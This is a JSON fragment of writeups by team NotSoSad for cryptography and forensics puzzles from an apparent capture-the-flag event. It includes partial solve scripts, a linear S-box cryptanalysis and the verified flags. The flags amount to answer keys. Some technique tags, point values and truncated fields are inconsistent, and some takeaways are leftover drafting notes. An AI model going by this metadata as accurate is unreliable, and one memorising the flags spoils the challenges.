    "codeSnippet": "import itertools\n\ndef rot(d, k):\n    for _ in range(k % 4):\n        d = {(c, 4 - r): ch for (r, c), ch in d.items()}\n    return d\n\ndef parse_grid(rows):\n    return {\n        (r, c): ch\n        for r, row in enumerate(rows)\n        for c, ch in enumerate(row)\n        if ch != '.'\n    }\n\nraw_plates = {\n    'G9': (parse_grid(['Z..W.', '.E...', 'G...C', '.....', '.B...']), 1),\n    'M1': (parse_grid(['..B..', '.R...', 'C....', 'I...H', '.....']), None),\n    'W2': (parse_grid(['.....', '....N', '.....', '....L', '..XVK']), None),\n    'Q3': (parse_grid(['...O.', '...T.', '.X.V.', '.P...', 'L....']), 1),\n    'H5': (parse_grid(['..B..', '...A.', 'C..G.', '.T..M', '...Z.']), None),\n    'K6': (parse_grid(['...N.', '.....', '...C.', '.E...', '..ZF.']), None),\n    'F2': (parse_grid(['.Z...', '.....', '...QP', '...D.', '...B.']), 1),\n    'B7': (parse_grid(['.....', 'M..I.', '.....', 'S....', '..B.V']), None),\n    'C3': (parse_grid(['O....', '.E...', 'Z....', '...V.', '...YN']), None),\n    'D8': (parse_grid(['....Z', '....U', '.V...', 'S....', '....F']), 0),\n}\n\nstates = [\n    [0, 1, 2, 3, 4],\n    [1, 0, 2, 3, 4],\n    [1, 2, 0, 3, 4],\n    [1, 2, 3, 0, 4],\n    [1, 2, 3, 4, 0],\n    [2, 1, 3, 4, 0],\n    [2, 3, 1, 4, 0],\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "The following items are unavailable from this conversation and should be recovered manually if needed for the final team PDF: 1. Official challenge category label for The Shifting Transmission (not included in the prompt text). 3. Platform submission confirmation showing that `BYPASS_CTF{ashes_remember_every_footstep_through_the_snow}` was accepted by the scoreboard. 4. Original artifact file & extracted PNGs: `/home/gulshan/Downloads/ctf/Shifting Transition` was not accessible at writeup generation time, so if you want to embed the actual PNG images in the final PDF (rather than the evidence placeholders above), re-extract the key frames (`frame_0001.png`, `frame_0050.png`, `frame_0140.png`",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "DSP / Audio",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Shifting Transmission"
      }
    ],
    "markdown": "# The Shifting Transmission\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** RSA, DSP / Audio, SAT / Z3 Solver\n\n## Objective\n> The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged transmission exposures remain in a recovered recording. Their order has been lost, some orientations are uncertain, and most of their symbols are missing. > > The archive preserves one final encrypted transmission. Reassemble the relay's changing key and recover what the survivors were trying to say. > > Everything you need is inside the video. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `The_Shifting_Transmission.avi` (45,707,214 bytes, workspace folder `/home/gulshan/Downloads/ctf/Shifting Transition`)\n\n## Triage & Recon\nAnalyzed provided Cryptography artifacts.\n\n## Core Approach\n#### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates (\"exposures\"), and a 40-character encrypted message. Eight of the ten exposures represent genuine states of a single 5×5 keyed alphabet (`I` and `J` merged as `I`) undergoing a fixed sequence of adjacent row swaps; two exposures are corrupted decoys, and several plates lack an orientation marker. The objective is to identify the 8 valid exposures, orient and order them to reconstruct the full 5×5 master grid, and decrypt the 40-symbol transmission to recover the flag. #### Tools Used - `ls`, `strings` (basic file and embedded-stri\n\n## Key Steps\n1. Challenge Description: > The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged trans\n2. Solution: #### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates (\"expo\n3. Step 1: find column-compatible 8-plate subsets and rotations: names = list(raw_plates.keys()) by_name = { n: [(k, rot(g, k))] if k is not None else [(rk, rot(g, rk)) for rk in range(4)] for n, (g, k) in raw_plates.items() } def comp\n4. Step 2: assign the 8 oriented plates to states[0..7]: p_names = [n for n, _, _ in chosen] p_items = [list(g.items()) for _, _, g in chosen] for perm in itertools.permutations(range(8)): master_to_ch, ch_to_master, ok = {}, {\n5. Step 3: decrypt ciphertext: ct = 'QYUOYXOFOFROXOGFXPSKNFYFOIFWCNKEUFUOVAKN' pt = [] for idx, ch in enumerate(ct): grid = [master[r] for r in states[(idx // 5) % 8]] for r in range(5): for c in range\n\n## Solve Script / Commands\n```python\nimport itertools\n\ndef rot(d, k):\n    for _ in range(k % 4):\n        d = {(c, 4 - r): ch for (r, c), ch in d.items()}\n    return d\n\ndef parse_grid(rows):\n    return {\n        (r, c): ch\n        for r, row in enumerate(rows)\n        for c, ch in enumerate(row)\n        if ch != '.'\n    }\n\nraw_plates = {\n    'G9': (parse_grid(['Z..W.', '.E...', 'G...C', '.....', '.B...']), 1),\n    'M1': (parse_grid(['..B..', '.R...', 'C....', 'I...H', '.....']), None),\n    'W2': (parse_grid(['.....', '....N', '.....', '....L', '..XVK']), None),\n    'Q3': (parse_grid(['...O.', '...T.', '.X.V.', '.P...', 'L....']), 1),\n    'H5': (parse_grid(['..B..', '...A.', 'C..G.', '.T..M', '...Z.']), None),\n    'K6': (parse_grid(['...N.', '.....', '...C.', '.E...', '..ZF.']), None),\n    'F2': (parse_grid(['.Z...', '.....', '...QP', '...D.', '...B.']), 1),\n    'B7': (parse_grid(['.....', 'M..I.', '.....', 'S....', '..B.V']), None),\n    'C3': (parse_grid(['O....', '.E...', 'Z....', '...V.', '...YN']), None),\n    'D8': (parse_grid(['....Z', '....U', '.V...', 'S....', '....F']), 0),\n}\n\nstates = [\n    [0, 1, 2, 3, 4],\n    [1, 0, 2, 3, 4],\n    [1, 2, 0, 3, 4],\n    [1, 2, 3, 0, 4],\n    [1, 2, 3, 4, 0],\n    [2, 1, 3, 4, 0],\n    [2, 3, 1, 4, 0],\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{ashes_remember_every_footstep_through_the_snow}\n```\n\n## Takeaway\nThe following items are unavailable from this conversation and should be recovered manually if needed for the final team PDF: 1. Official challenge category label for The Shifting Transmission (not included in the prompt text). 3. Platform submission confirmation showing that `BYPASS_CTF{ashes_remember_every_footstep_through_the_snow}` was accepted by the scoreboard. 4. Original artifact file & extracted PNGs: `/home/gulshan/Downloads/ctf/Shifting Transition` was not accessible at writeup generation time, so if you want to embed the actual PNG images in the final PDF (rather than the evidence placeholders above), re-extract the key frames (`frame_0001.png`, `frame_0050.png`, `frame_0140.png`\n"
  },
  {
    "id": "cryptography-the-vaccine-courier-cryptography-bypass-ctf-2026-27",
    "slug": "the-vaccine-courier-cryptography-bypass-ctf-2026-27",
    "title": "The Vaccine Courier (Cryptography, Bypass CTF 2026–27)",
    "category": "Cryptography",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{50m3wh3r3_83y0nd_7h3_w4ll}",
    "techniques": [
      "Reed-Solomon / ECC",
      "RANSAC"
    ],
    "summary": "Approach-First Cryptographic & Error-Correction Analysis: VAC4 Container Triage, Multi-ECC Record Recovery, F_257 RANSAC/RS & 22-Page Chained Notebook Decryption",
    "objective": "The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_1798571959905_ba13bcc4.dat). An approach-first workflow begins with non-destructive container triage: verifying the VAC4 magic header, uint32le payload length (139,180 bytes), SHA-256 digest, and embedded JSON structure (records[0..4] and notebook.pages[1..22]). Decoding all five noisy/encoded records (Hamming(8,4), Affine Boolean, Linear basis, Viterbi convolutional, and F_257 RANSAC) yields the 49-byte token (d8bfe0cff6...5263419e) that seeds a 22-page HMAC-SHA256 + zlib-compressed notebook chain, culminating in intermediate token M2HKUW7ZK3YT3KW7JUUZGHLZ9Y42THJBU6RS9A9V7XBB6DQJ and Page 22 recovery of BYPASS_CTF{50m3wh3r3_83y0nd_7h3_w4ll}.",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.",
    "keySteps": [
      "Executive Summary: The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_179857195990",
      "Record Recovery & Chained Decryption Pipeline: 3.1 Container Triage & Integrity Verification",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.",
      "Lessons Learned & Hardening: Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded JSON or binary"
    ],
    "codeSnippet": "",
    "takeaway": "Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded JSON or binary payloads.\nMulti-Stage ECC Validation: Verify each ECC/polynomial decoder (Hamming(8,4), Viterbi, F_257 RANSAC/RS) independently against known syndromes or consensus thresholds before concatenating the 49-byte token.\nAuthenticated Chaining Guardrails: Authenticate every intermediate link in chained HMAC-SHA256 + zlib pipelines so corrupted shares or padding errors are caught immediately at the failing page.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RANSAC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Vaccine Courier (Cryptography, Bypass CTF 2026–27)"
      }
    ],
    "markdown": "# The Vaccine Courier (Cryptography, Bypass CTF 2026–27)\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Reed-Solomon / ECC, RANSAC\n\n## Objective\nThe Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_1798571959905_ba13bcc4.dat). An approach-first workflow begins with non-destructive container triage: verifying the VAC4 magic header, uint32le payload length (139,180 bytes), SHA-256 digest, and embedded JSON structure (records[0..4] and notebook.pages[1..22]). Decoding all five noisy/encoded records (Hamming(8,4), Affine Boolean, Linear basis, Viterbi convolutional, and F_257 RANSAC) yields the 49-byte token (d8bfe0cff6...5263419e) that seeds a 22-page HMAC-SHA256 + zlib-compressed notebook chain, culminating in intermediate token M2HKUW7ZK3YT3KW7JUUZGHLZ9Y42THJBU6RS9A9V7XBB6DQJ and Page 22 recovery of BYPASS_CTF{50m3wh3r3_83y0nd_7h3_w4ll}.\n\n## Triage & Recon\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.\n\n## Core Approach\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.\n\n## Key Steps\n1. Executive Summary: The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_179857195990\n2. Record Recovery & Chained Decryption Pipeline: 3.1 Container Triage & Integrity Verification\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.\n4. Lessons Learned & Hardening: Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded JSON or binary\n\n## Verified Flag\n```text\nBYPASS_CTF{50m3wh3r3_83y0nd_7h3_w4ll}\n```\n\n## Takeaway\nContainer Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded JSON or binary payloads.\nMulti-Stage ECC Validation: Verify each ECC/polynomial decoder (Hamming(8,4), Viterbi, F_257 RANSAC/RS) independently against known syndromes or consensus thresholds before concatenating the 49-byte token.\nAuthenticated Chaining Guardrails: Authenticate every intermediate link in chained HMAC-SHA256 + zlib pipelines so corrupted shares or padding errors are caught immediately at the failing page.\n"
  },
  {
    "id": "cryptography-vantage-cryptography-200-pts",
    "slug": "vantage-cryptography-200-pts",
    "title": "VANTAGE (Cryptography, 200 pts)",
    "category": "Cryptography",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{4ff1n3_c1ph3r_f4k3_sb0x_l1n34r_br34k_129_qu3r13s}",
    "techniques": [
      "AES-GCM",
      "GF(2) / Linear Algebra",
      "ELF / Binary RE"
    ],
    "summary": "Approach-First Algebraic Cryptanalysis: GF(2)-Linear S-Box Reduction, Known-Plaintext CTR Key Cancellation & Full 128-Bit Key Recovery via Gauss-Jordan Elimination",
    "objective": "VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although the cipher mimics AES-style architecture—with an 8-bit S-box, GF(2^8) MDS/MixColumns diffusion, round-constant XORs, and a 10-round key schedule—an algebraic audit reveals a fatal flaw: the S-box is defined as _rotl8(gmul(x, 0x03), 1), which is strictly linear over GF(2). With zero nonlinear operations anywhere in the cipher, all 10 rounds collapse into a single GF(2)-affine map E_K(X) = A*X ^ B*K ^ C, allowing immediate decryption of all 76 bytes from the 16-byte known header 'vantage-markets:' and exact 128-bit master key recovery via GF(2) Gauss-Jordan elimination.\n2. Cipher Spec Audit (cipher.py & output.txt)\nReviewing cipher.py establishes the exact encryption structure before attempting any cryptanalysis:",
    "triage": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "keySteps": [
      "Executive Summary: VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although ",
      "Known-Plaintext Keystream & Key Recovery Workflow: 4.1 Step 1 — Keystream Recovery via Known Header (0 Key Queries)",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.",
      "Remediation Notes: Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followe"
    ],
    "codeSnippet": "",
    "takeaway": "Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followed by an affine transform, as in AES) so rounds cannot collapse into A*X ^ B*K ^ C.\nAdopt Standard Primitives: Use a standardized, vetted authenticated cipher (AES-GCM or ChaCha20-Poly1305) rather than custom SPN constructions.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify VANTAGE (Cryptography, 200 pts)"
      }
    ],
    "markdown": "# VANTAGE (Cryptography, 200 pts)\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** AES-GCM, GF(2) / Linear Algebra, ELF / Binary RE\n\n## Objective\nVANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although the cipher mimics AES-style architecture—with an 8-bit S-box, GF(2^8) MDS/MixColumns diffusion, round-constant XORs, and a 10-round key schedule—an algebraic audit reveals a fatal flaw: the S-box is defined as _rotl8(gmul(x, 0x03), 1), which is strictly linear over GF(2). With zero nonlinear operations anywhere in the cipher, all 10 rounds collapse into a single GF(2)-affine map E_K(X) = A*X ^ B*K ^ C, allowing immediate decryption of all 76 bytes from the 16-byte known header 'vantage-markets:' and exact 128-bit master key recovery via GF(2) Gauss-Jordan elimination.\n2. Cipher Spec Audit (cipher.py & output.txt)\nReviewing cipher.py establishes the exact encryption structure before attempting any cryptanalysis:\n\n## Triage & Recon\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Core Approach\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Key Steps\n1. Executive Summary: VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although \n2. Known-Plaintext Keystream & Key Recovery Workflow: 4.1 Step 1 — Keystream Recovery via Known Header (0 Key Queries)\n3. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.\n4. Remediation Notes: Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followe\n\n## Verified Flag\n```text\nBYPASS_CTF{4ff1n3_c1ph3r_f4k3_sb0x_l1n34r_br34k_129_qu3r13s}\n```\n\n## Takeaway\nEnforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followed by an affine transform, as in AES) so rounds cannot collapse into A*X ^ B*K ^ C.\nAdopt Standard Primitives: Use a standardized, vetted authenticated cipher (AES-GCM or ChaCha20-Poly1305) rather than custom SPN constructions.\n"
  },
  {
    "id": "cryptography-when-the-network-went-dark",
    "slug": "when-the-network-went-dark",
    "title": "When the Network Went Dark",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS{the_infection_outlived_the_network_bb44fd920c4bb893a5893dbd70065310}",
    "techniques": [
      "Lattice / LLL"
    ],
    "summary": "> Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals ",
    "objective": "> Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals has survived. Flag format: `BYPASS{...}` Provided Resources: - `cordyceps.py` - `recovered_signal.json` The files were supplied in `when_the_network_went_dark.zip`.",
    "triage": "Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the form: where `t` is a profile index, `g` is a multiplier, `a` is a 38-element vector, and `b` is a six-element modular observation. The hidden profile is constructed from six small values and derived products: Each profile therefore has thirteen structured entries. The observation equation combines a random 38-dimensional component with a contribution from the structured profile and a 13-by-6 secret matrix. The JSON artifact contains twelve captures and a three-element `transmission` array. The three transmission elements are ",
    "approach": "1. Inspect the generator and capture structure. The supplied files were `cordyceps.py` and `recovered_signal.json`. The generator established the dimensions, modulus list, profile construction, modular observation equation and transmission format. 2. Combine the twelve modular captures. Observations from all twelve moduli were combined into a common lattice. This exploited the shared hidden profile structure across captures rather than treating each modular system independently. Exact lattice basis construction and reduction commands: Unavailable. 3. Apply LLL and recover the shared hidden profile space. LLL lattice reduction was applied to recover the shared profile space. The six canonical",
    "keySteps": [
      "When the Network Went Dark: Points: 200 Author: `jasuskixd` Category: Cryptography — Lattice Reduction",
      "Challenge Description: > Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupte",
      "Challenge Overview: The challenge generated twelve modular captures containing noisy linear observations of hidden structured profiles. The objective was to recover the shared hidden profile",
      "Tools Used: - Python 3 - Lattice reduction using LLL - SHA-256 - SHAKE-256 - HMAC-SHA256 - JSON serialization Unavailable: The exact LLL implementation/library, version, solver scrip",
      "Initial Observations: Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the f"
    ],
    "codeSnippet": "stream = hashlib.shake_256(\n    b\"radio\\x00\" + key + nonce\n).digest(len(flag))\n\nciphertext = bytes(a ^ b for a, b in zip(flag, stream))\n\ntag = hmac.digest(\n    key,\n    b\"verify\\x00\" + nonce + ciphertext,\n    \"sha256\"\n)",
    "takeaway": "The recovered flag is: Verification: The computed HMAC-SHA256 exactly matches the authentication tag contained in the transmission. The flag is reported as cryptographically verified, not guessed. Evidence available: - `when_the_network_went_dark.zip` - `cordyceps.py` — challenge generator and cryptographic construction. - `recovered_signal.json` — twelve modular captures and sealed transmission. - The recovered flag and HMAC verification result supplied with the challenge information. Evidence unavailable: - Original successful solver script and complete LLL basis construction. - LLL library/version and exact invocation. - Intermediate recovered profiles and matrices. - Captured terminal ou",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify When the Network Went Dark"
      }
    ],
    "markdown": "# When the Network Went Dark\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL\n\n## Objective\n> Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals has survived. Flag format: `BYPASS{...}` Provided Resources: - `cordyceps.py` - `recovered_signal.json` The files were supplied in `when_the_network_went_dark.zip`.\n\n## Triage & Recon\nInspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the form: where `t` is a profile index, `g` is a multiplier, `a` is a 38-element vector, and `b` is a six-element modular observation. The hidden profile is constructed from six small values and derived products: Each profile therefore has thirteen structured entries. The observation equation combines a random 38-dimensional component with a contribution from the structured profile and a 13-by-6 secret matrix. The JSON artifact contains twelve captures and a three-element `transmission` array. The three transmission elements are \n\n## Core Approach\n1. Inspect the generator and capture structure. The supplied files were `cordyceps.py` and `recovered_signal.json`. The generator established the dimensions, modulus list, profile construction, modular observation equation and transmission format. 2. Combine the twelve modular captures. Observations from all twelve moduli were combined into a common lattice. This exploited the shared hidden profile structure across captures rather than treating each modular system independently. Exact lattice basis construction and reduction commands: Unavailable. 3. Apply LLL and recover the shared hidden profile space. LLL lattice reduction was applied to recover the shared profile space. The six canonical\n\n## Key Steps\n1. When the Network Went Dark: Points: 200 Author: `jasuskixd` Category: Cryptography — Lattice Reduction\n2. Challenge Description: > Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupte\n3. Challenge Overview: The challenge generated twelve modular captures containing noisy linear observations of hidden structured profiles. The objective was to recover the shared hidden profile\n4. Tools Used: - Python 3 - Lattice reduction using LLL - SHA-256 - SHAKE-256 - HMAC-SHA256 - JSON serialization Unavailable: The exact LLL implementation/library, version, solver scrip\n5. Initial Observations: Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the f\n\n## Solve Script / Commands\n```python\nstream = hashlib.shake_256(\n    b\"radio\\x00\" + key + nonce\n).digest(len(flag))\n\nciphertext = bytes(a ^ b for a, b in zip(flag, stream))\n\ntag = hmac.digest(\n    key,\n    b\"verify\\x00\" + nonce + ciphertext,\n    \"sha256\"\n)\n```\n\n## Verified Flag\n```text\nBYPASS{the_infection_outlived_the_network_bb44fd920c4bb893a5893dbd70065310}\n```\n\n## Takeaway\nThe recovered flag is: Verification: The computed HMAC-SHA256 exactly matches the authentication tag contained in the transmission. The flag is reported as cryptographically verified, not guessed. Evidence available: - `when_the_network_went_dark.zip` - `cordyceps.py` — challenge generator and cryptographic construction. - `recovered_signal.json` — twelve modular captures and sealed transmission. - The recovered flag and HMAC verification result supplied with the challenge information. Evidence unavailable: - Original successful solver script and complete LLL basis construction. - LLL library/version and exact invocation. - Intermediate recovered profiles and matrices. - Captured terminal ou\n"
  },
  {
    "id": "forensics-a-photograph-of-sarah",
    "slug": "a-photograph-of-sarah",
    "title": "A Photograph of Sarah",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{4_m3m0ry_7h3_w0rld_c4nn07_3r453}",
    "techniques": [
      "AES-GCM",
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra"
    ],
    "summary": "> A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several",
    "objective": "> A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several of the exposures look distorted, while others have tiny differences that seem deliberate. Someone used the surviving image record to preserve a message that could not safely be written on paper. > > Flag format: `BYPASS_CTF{...}` Provided Resources:",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`PHOT4`) holding calibration metadata for 8 paired `19×19` grayscale image panels and a 21-page encrypted notebook (`sealed field notes`). Solving the BMP panels produces the initial 40-byte hex token, which decrypts page 1. Each subsequent page `1..20` is a self-contained algorithmic/forensic puzzle whose exact canonical answer decrypts the next page, culminating in page 21 containing the literal flag. #### Tools Used - Shell utilities: `ls`, `file` - Python 3 standard library: `struct`, `json`, `hashlib`, `hmac`, `base64`, `",
    "keySteps": [
      "Challenge Description: > A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photograph",
      "Solution: #### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`P",
      "C. Missing Information: 1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official cat"
    ],
    "codeSnippet": "import json, hashlib, hmac, base64, struct, zlib\n\nwith open(\"phot4.json\") as f:\n    NB = json.load(f)[\"notebook\"]\nSALT = bytes.fromhex(NB[\"salt\"])\n\ndef decrypt_and_save(n, prev_answer):\n    page = NB[\"pages\"][n-1]\n    assert page[\"number\"] == n\n    key = hashlib.sha256(prev_answer.encode(\"utf-8\") + SALT).digest()\n    ct = base64.b64decode(page[\"body\"])\n    ks = bytearray()\n    counter = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack(\">HI\", n, counter), hashlib.sha256).digest())\n        counter += 1\n    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks)))\n    assert hashlib.sha256(pt).hexdigest() == page[\"sha256\"], f\"SHA mismatch on page {n}\"\n    text = pt.decode(\"utf-8\")\n    with open(f\"page_{n:02d}.txt\", \"w\") as f:\n        f.write(text)\n    print(f\"=== PAGE {n} (len={len(text)}) ===\")\n    try:\n        obj = json.loads(text)\n        print(\"Description:\\n\", obj.get(\"description\", \"\"))\n        for k, v in obj.items():\n            if k in (\"description\", \"evidence\"):\n                continue\n            print(f\"  {k}: {v}\")\n        if \"evidence\" in obj:\n            print(\"Evidence:\")\n            for e in obj[\"evidence\"]:\n                extra = \"\"\n                if \"base64\" in e: extra += f\" b64={len(e['base64'])}\"\n                if \"json\" in e: extra += f\" json_keys={list(e['json'].keys()) if isinstance(e['json'], dict) else type(e['json']).__name__}\"\n                if \"text\" in e: extra += f\" text_len={len(e['text'])}\"\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official category from the competition scoreboard. 2. Reference PDF Formatting Check: The message referenced `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`, but that PDF was not attached to this conversation, so exact visual layout/styling could not be compared directly against last year's PDF. 4. Full Stage 19 Canonical Answer: Saved intact on disk at `scratch/ans_19.txt` (1,748 bytes); intentionally referenced rather than pasted inline to keep the writeup readable.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify A Photograph of Sarah"
      }
    ],
